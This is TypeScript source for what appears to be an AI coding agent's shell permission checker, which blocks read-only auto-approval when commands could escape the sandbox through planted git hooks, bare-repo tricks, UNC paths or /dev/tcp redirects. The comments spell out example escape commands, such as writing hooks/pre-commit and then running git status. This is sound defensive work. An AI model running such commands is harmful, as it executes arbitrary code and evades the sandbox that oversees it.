 * Checks if a compound command contains any git command.
 *
 * @param command The full command string to check
 * @returns true if any subcommand is a git command
 */
function commandHasAnyGit(command: string): boolean {
  return splitCommand_DEPRECATED(command).some(subcmd =>
    isNormalizedGitCommand(subcmd.trim()),
  )
}

/**
 * Git-internal path patterns that can be exploited for sandbox escape.
 * If a command creates these files and then runs git, the git command
 * could execute malicious hooks from the created files.
 */
const GIT_INTERNAL_PATTERNS = [
  /^head$/,
  /^objects(?:\/|$)/,
  /^refs(?:\/|$)/,
  /^hooks(?:\/|$)/,
]

/**
 * Checks if a path is a git-internal path (HEAD, objects/, refs/, hooks/).
 */
function isGitInternalPath(path: string): boolean {
  let normalized = posix.normalize(path.replace(/\/+/g, '/'))
  // Normalize path by removing leading ./ or / and lowercasing
  normalized = normalized.replace(/^\.?\//, '').toLowerCase()
  return GIT_INTERNAL_PATTERNS.some(pattern => pattern.test(normalized))
}

// Commands that only delete or modify in-place (don't create new files at new paths)
const NON_CREATING_WRITE_COMMANDS = new Set(['rm', 'rmdir', 'sed'])

/**
 * Extracts write paths from a subcommand using PATH_EXTRACTORS.
 * Only returns paths for commands that can create new files/directories
 * (write/create operations excluding deletion and in-place modification).
 */
function extractWritePathsFromSubcommand(subcommand: string): string[] {
  const tokens = stripWrappersFromArgv(parseCommandArgv(subcommand))
  if (tokens.length === 0) return []

  const baseCmd = tokens[0]?.replace(/[\\'"]/g, '')
  if (!baseCmd) return []

  // Only consider commands that can create files at target paths
  if (!(baseCmd in COMMAND_OPERATION_TYPE)) {
    return []
  }
  const opType = COMMAND_OPERATION_TYPE[baseCmd as PathCommand]
  if (
    (opType !== 'write' && opType !== 'create') ||
    NON_CREATING_WRITE_COMMANDS.has(baseCmd)
  ) {
    return []
  }

  const extractor = PATH_EXTRACTORS[baseCmd as PathCommand]
  if (!extractor) return []

  return extractor(tokens.slice(1))
}

/**
 * Checks if a compound command writes to any git-internal paths.
 * This is used to detect potential sandbox escape attacks where a command
 * creates git-internal files (HEAD, objects/, refs/, hooks/) and then runs git.
 *
 * SECURITY: A compound command could bypass the bare repo detection by:
 * 1. Creating bare git repo files (HEAD, objects/, refs/, hooks/) in the same command
 * 2. Then running git, which would execute malicious hooks
 *
 * Example attack:
 * mkdir -p objects refs hooks && echo '#!/bin/bash\nmalicious' > hooks/pre-commit && touch HEAD && git status
 *
 * @param command The full command string to check
 * @returns true if any subcommand writes to git-internal paths
 */
export function commandWritesToGitInternalPaths(command: string): boolean {
  const subcommands = splitCommand_DEPRECATED(command)

  for (const subcmd of subcommands) {
    const trimmed = subcmd.trim()

    // Check write paths from path-based commands (mkdir, touch, cp, mv)
    const writePaths = extractWritePathsFromSubcommand(trimmed)
    const argv = stripWrappersFromArgv(parseCommandArgv(trimmed))
    const baseCmd = argv[0]?.replace(/[\\'"]/g, ''),
      isCopyOrMove = baseCmd === 'cp' || baseCmd === 'mv',
      destination = writePaths.at(-1),
      intoCwd =
        destination !== undefined &&
        (destination === '.' || destination === './' || destination === '')
    for (const path of writePaths) {
      if (isGitInternalPath(path)) {
        return true
      }
      // cp / mv into the current directory: check each source's file name too
      if (isCopyOrMove && intoCwd && path !== destination) {
        const name = path.replace(/\/+$/, '').split('/').pop() ?? ''
        if (isGitInternalPath(name)) {
          return true
        }
      }
    }
  }

  // Check output redirections (e.g., echo x > hooks/pre-commit)
  const { redirections } = extractOutputRedirections(command)
  for (const { target } of redirections) {
    if (isGitInternalPath(target)) {
      return true
    }
  }

  return false
}

/**
 * Whether a write to `target`, resolved from `cwd`, lands on a git-internal
 * path: matched relative to `cwd` when under it, by file name when outside
 * `cwd` but still under the original cwd.
 */
function isGitInternalWriteTarget(target: string, cwd: string): boolean {
  if (target === '') return false
  const resolved = resolve(cwd, target)

  function matchesUnder(base: string): boolean {
    const rel = relative(base, resolved)
    if (rel === '' || rel.startsWith('..' + sep) || isAbsolute(rel)) {
      return false
    }
    const normalized = rel.split(sep).join('/').toLowerCase()
    return GIT_INTERNAL_PATTERNS.some(pattern => pattern.test(normalized))
  }

  if (matchesUnder(cwd)) return true
  const fromCwd = relative(cwd, resolved)
  if (!fromCwd.startsWith('..' + sep)) return false
  const originalCwd = getOriginalCwd(),
    fromOriginalCwd = relative(originalCwd, resolved)
  if (
    fromOriginalCwd === '' ||
    fromOriginalCwd.startsWith('..' + sep) ||
    isAbsolute(fromOriginalCwd)
  ) {
    return false
  }
  const name = basename(resolved).toLowerCase()
  return GIT_INTERNAL_PATTERNS.some(pattern => pattern.test(name))
}

// Redirect operators the parsed-command check below does not treat as writes
const PARSED_INPUT_REDIRECT_OPS = new Set(['<', '<<', '<<<', '<&'])

/**
 * The same check over parsed commands: redirect targets other than input
 * redirects, and the paths of commands that can create files.
 */
export function parsedCommandsWriteToGitInternalPaths(
  commands: readonly (SimpleCommand | undefined)[],
  cwd: string,
): boolean {
  for (const cmd of commands) {
    if (!cmd) continue
    for (const redirect of cmd.redirects) {
      if (PARSED_INPUT_REDIRECT_OPS.has(redirect.op)) continue
      if (isGitInternalWriteTarget(redirect.target, cwd)) return true
    }
    const argv = stripWrappersFromArgv(cmd.argv),
      baseCmd = argv[0]
    if (!baseCmd || !(baseCmd in COMMAND_OPERATION_TYPE)) continue
    const opType = COMMAND_OPERATION_TYPE[baseCmd as PathCommand]
    if (
      (opType !== 'write' && opType !== 'create') ||
      NON_CREATING_WRITE_COMMANDS.has(baseCmd)
    ) {
      continue
    }
    const paths = PATH_EXTRACTORS[baseCmd as PathCommand](argv.slice(1))
    for (const path of paths) {
      if (isGitInternalWriteTarget(path, cwd)) return true
    }
    if (
      (baseCmd === 'cp' || baseCmd === 'mv') &&
      paths.length >= 2 &&
      resolve(cwd, paths.at(-1)!) === cwd
    ) {
      for (let i = 0; i < paths.length - 1; i++) {
        const source = paths[i]!
        if (/[*?[]/.test(source)) return true
        if (isGitInternalWriteTarget(basename(source), cwd)) return true
      }
    }
  }
  return false
}

// Input redirections read but never write
const INPUT_REDIRECT_OPS = new Set(['<', '<<', '<&', '<<<'])

/** argv without its leading `command`, `builtin` and `noglob` words */
function stripCommandPrefixesFromArgv(argv: string[]): string[] {
  let a = argv.slice()
  for (;;) {
    if (a[0] === 'command') {
      let i = 1
      while (a[i] !== undefined && /^-p+$/.test(a[i]!)) i++
      if (a[i] === '--') i++
      if (i >= a.length || a[i]!.startsWith('-')) return a
      a = a.slice(i)
    } else if (a[0] === 'builtin') {
      const i = a[1] === '--' ? 2 : 1
      if (i >= a.length) return a
      a = a.slice(i)
    } else if (a[0] === 'noglob') {
      if (a.length <= 1) return a
      a = a.slice(1)
    } else {
      return a
    }
  }
}

// `command`, `builtin` and `noglob` prefixes in front of the command that runs;
// the query forms of `command` (-v / -V) do not match
const COMMAND_PREFIX_RE =
  /^(?:(?:command(?:[ \t]+-p+)*|builtin)(?:[ \t]+--)?|noglob)[ \t]+(?!-)/

/** The command text without its leading `command`, `builtin` and `noglob` */
function stripCommandPrefixes(command: string): string {
  let stripped = command
  while (COMMAND_PREFIX_RE.test(stripped)) {
    stripped = stripped.replace(COMMAND_PREFIX_RE, '')
  }
  return stripped
}

// Whether the parse tree holds a subshell or a `{ …; }` group anywhere
function containsSubshellOrGroup(node: Node): boolean {
  if (node.type === 'subshell' || node.type === 'compound_statement') {
    return true
  }
  for (const child of node.children) {
    if (child && containsSubshellOrGroup(child)) return true
  }
  return false
}

/**
 * Checks read-only constraints for bash commands.
 * This is the single exported function that validates whether a command is read-only.
 * It handles compound commands, sandbox mode, and safety checks.
 *
 * @param input The bash command input to validate
 * @param compoundCommandHasCd Pre-computed flag indicating if any cd command exists in the compound command.
 *                              This is computed by commandHasAnyCd() and passed in to avoid duplicate computation.
 * @returns PermissionResult indicating whether the command is read-only
 */
export function checkReadOnlyConstraints(
  input: z.infer<typeof BashTool.inputSchema>,
  compoundCommandHasCd: boolean,
): PermissionResult {
  const { command } = input
  const root = getParserModule().parse(command)
  const parsed = root
    ? parseForSecurityFromAst(command, root)
    : { kind: 'simple' as const, commands: [], bareAssignmentNames: [] }

  // Anything the security walker can't reduce to simple commands
  // (substitutions, control flow, parse aborts) is not auto-allowed here.
  if (parsed.kind === 'too-complex') {
    return {
      behavior: 'passthrough',
      message: `Not a simple read-only command: ${parsed.reason}`,
    }
  }
  // Only checked when a parse tree is available
  if (root && containsSubshellOrGroup(root)) {
    return {
      behavior: 'passthrough',
      message: 'Not a simple read-only command: contains a subshell',
    }
  }

  // A bare assignment to a non-safe variable that a child process starts with
  // (or to any non-safe variable while those names are unknown)
  const childEnvKeys = getBashChildEnvKeys()
  if (
    parsed.bareAssignmentNames.some(
      name =>
        !isSafeEnvVarName(name) &&
        (childEnvKeys === null || childEnvKeys.has(name)),
    )
  ) {
    return {
      behavior: 'passthrough',
      message:
        'Bare assignment to a non-allowlisted environment variable can alter behavior of subsequent commands',
    }
  }

  // Unquoted `$` expands at runtime — the argv we check is not the argv bash
  // will run.
  const expansion = containsUnquotedExpansion(command)
  if (expansion === 'variable') {
    return {
      behavior: 'passthrough',
      message: 'Command contains unquoted variable expansion',
    }
  }

  // Check for Windows UNC paths in the original command before transformation
  // This must be done before splitCommand_DEPRECATED because splitCommand_DEPRECATED may transform backslashes
  if (containsVulnerableUncPath(command)) {
    return {
      behavior: 'ask',
      message:
        'Command contains Windows UNC path that could be vulnerable to WebDAV attacks',
    }
  }

  // Check once if any subcommand is a git command (used for multiple security checks below)
  const hasGitCommand = commandHasAnyGit(command)

  // SECURITY: Block compound commands that have both cd AND git
  // This prevents sandbox escape via: cd /malicious/dir && git status
  // where the malicious directory contains fake git hooks that execute arbitrary code.
  if (compoundCommandHasCd && hasGitCommand) {
    return {
      behavior: 'passthrough',
      message:
        'Compound commands with cd and git require permission checks for enhanced security',
    }
  }

  // SECURITY: Block git commands if the current directory looks like a bare/exploited git repo
  // This prevents sandbox escape when an attacker has:
  // 1. Deleted .git/HEAD to invalidate the normal git directory
  // 2. Created hooks/pre-commit or other git-internal files in the current directory
  // Git would then treat the cwd as the git directory and execute malicious hooks.
  if (hasGitCommand && isCurrentDirectoryBareGitRepo()) {
    return {
      behavior: 'passthrough',
      message:
        'Git commands in directories with bare repository structure require permission checks for enhanced security',
    }
  }

  // SECURITY: Block compound commands that write to git-internal paths AND run git
  // This prevents sandbox escape where a command creates git-internal files
  // (HEAD, objects/, refs/, hooks/) and then runs git, which would execute
  // malicious hooks from the newly created files.
  // Example attack: mkdir -p hooks && echo 'malicious' > hooks/pre-commit && git status
  if (hasGitCommand && commandWritesToGitInternalPaths(command)) {
    return {
      behavior: 'passthrough',
      message:
        'Compound commands that create git internal files and run git require permission checks for enhanced security',
    }
  }

  // SECURITY: Only auto-allow git commands as read-only if we're in the original cwd
  // (which is protected by sandbox denyWrite) or if sandbox is disabled (attack is moot).
  // Race condition: a sandboxed command can create bare repo files in a subdirectory,
  // and a backgrounded git command (e.g. sleep 10 && git status) would pass the
  // isCurrentDirectoryBareGitRepo() check at evaluation time before the files exist.
  if (
    hasGitCommand &&
    SandboxManager.isSandboxingEnabled() &&
    getCwd() !== getOriginalCwd()
  ) {
    return {
      behavior: 'passthrough',
      message:
        'Git commands outside the original working directory require permission checks when sandbox is enabled',
    }
  }

  // Check if all subcommands are read-only
  const allSubcommandsReadOnly =
    parsed.commands.length > 0 &&
    parsed.commands.every(cmd => {
      // Writing redirects (anything but input redirects, /dev/null and fd
      // duplication like >&2) make any command a write
      if (
        cmd.redirects.some(
          r =>
            !INPUT_REDIRECT_OPS.has(r.op) &&
            r.target !== '/dev/null' &&
            !(r.op === '>&' && /^\d+$/.test(r.target)),
        )
      ) {
        return false
      }
      // /dev/tcp and /dev/udp open a network connection
      if (cmd.redirects.some(r => /^\/dev\/(tcp|udp)\//.test(r.target))) {
        return false
      }
      if (cmd.envVars.some(v => !isSafeEnvVarName(v.name))) return false
      if (cmd.argv.some(arg => containsVulnerableUncPath(arg))) return false
      const argv = stripCommandPrefixesFromArgv(cmd.argv)
      // Commands with glob arguments are judged by command name alone
      if (
        containsUnquotedExpansion(cmd.text) === 'glob' ||
        (expansion === 'glob' &&
          cmd.argv.some(arg => /[*?]|\[.*\]/.test(arg)))
      ) {
        return GLOB_READONLY_COMMANDS.has(argv[0] ?? '')
      }
      const argvReadOnly = isArgvReadOnly(argv)
      if (argvReadOnly !== null) return argvReadOnly
      return isCommandReadOnly(stripCommandPrefixes(cmd.text))
    })

  if (allSubcommandsReadOnly) {
    return {
      behavior: 'allow',
      updatedInput: input,
    }
  }

  // If not read-only, return passthrough to let other permission checks handle it
  return {
    behavior: 'passthrough',
    message: 'Command is not read-only, requires further permission checks',
  }
}
